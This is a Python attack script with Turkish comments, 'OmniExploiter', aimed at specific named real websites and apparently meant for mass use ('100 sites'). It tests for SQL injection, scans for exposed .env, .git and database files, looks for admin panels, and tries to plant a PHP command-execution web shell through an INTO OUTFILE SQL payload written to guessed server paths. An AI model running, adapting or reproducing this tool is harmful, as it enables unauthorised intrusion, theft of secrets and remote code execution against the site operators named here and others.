import requests
import time
import random

# Renkler ve Durumlar
G = '\033[92m'  # Başarılı
R = '\033[91m'  # Başarısız
Y = '\033[93m'  # Deniyor
E = '\033[0m'   # Sıfırla

class OmniExploiter:
    def __init__(self, target_url):
        self.target = target_url
        self.base_url = target_url.split('?')[0].rsplit('/', 1)[0]
        self.headers = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'}

    def start_scan(self):
        print(f"\n{Y}[*] Hedef Analiz Ediliyor: {self.target}{E}")
        
        # 1. ADIM: SQL ENJEKSİYON TESTİ (Hata ve Zaman Bazlı)
        if self.check_sql():
            print(f"{G}[+] SQL Açığı Onaylandı!{E}")
            # Eğer SQL varsa Shell Yazmayı Dene
            self.try_shell_write()
        
        # 2. ADIM: HASSAS DOSYA VE DİZİN TARAMASI (.env, .git, config)
        self.scan_sensitive_files()
        
        # 3. ADIM: ADMİN PANELİ VE ZAYIF ŞİFRE KEŞFİ
        self.find_admin_panel()

    def check_sql(self):
        payloads = ["'", "''", "'))", "\"", "sleep(5)"]
        for p in payloads:
            try:
                start_time = time.time()
                res = requests.get(self.target + p, timeout=10)
                if any(msg in res.text for msg in ["SQL syntax", "mysql_", "PDOException"]):
                    return True
                if (time.time() - start_time) > 5: # Zaman bazlı açık
                    return True
            except: pass
        return False

    def scan_sensitive_files(self):
        files = ['/.env', '/.git/config', '/phpinfo.php', '/config.php.bak', '/database.sql']
        for f in files:
            try:
                res = requests.get(self.base_url + f, timeout=5)
                if res.status_code == 200 and len(res.text) > 0:
                    print(f"{G}[!] HASSAS DOSYA BULUNDU: {self.base_url + f}{E}")
            except: pass

    def find_admin_panel(self):
        panels = ['/admin', '/administrator', '/cp', '/wp-login.php', '/login.php']
        for p in panels:
            try:
                res = requests.get(self.base_url + p, timeout=5)
                if res.status_code == 200:
                    print(f"{G}[+] ADMİN PANELİ TESPİT EDİLDİ: {self.base_url + p}{E}")
            except: pass

    def try_shell_write(self):
        # Önceki hata ekranlarından aldığımız yolları dener
        roots = ['/var/www/html', '/www/wwwroot/qufumarathon.com', '/home/ghpartsh/public_html']
        shell_payload = "<?php system($_GET['cmd']); ?>"
        for r in roots:
            # SQL üzerinden dosya bırakma denemesi
            sql_payload = f" UNION SELECT 1,2,3,'{shell_payload}' INTO OUTFILE '{r}/info.php' -- -"
            try:
                requests.get(self.target + sql_payload)
                # Kontrol et
                if requests.get(self.base_url + "/info.php").status_code == 200:
                    print(f"{G}[!!!] SHELL BAŞARIYLA YÜKLENDİ: {self.base_url}/info.php?cmd=ls{E}")
                    return
            except: pass

# 100 Site İçin Döngü
targets = ["https://www.ghparts.hu/product.php?id=99", "http://qufumarathon.com/admin.php"] # Listeyi çoğaltabilirsin
for t in targets:
    bot = OmniExploiter(t)
    bot.start_scan()
  
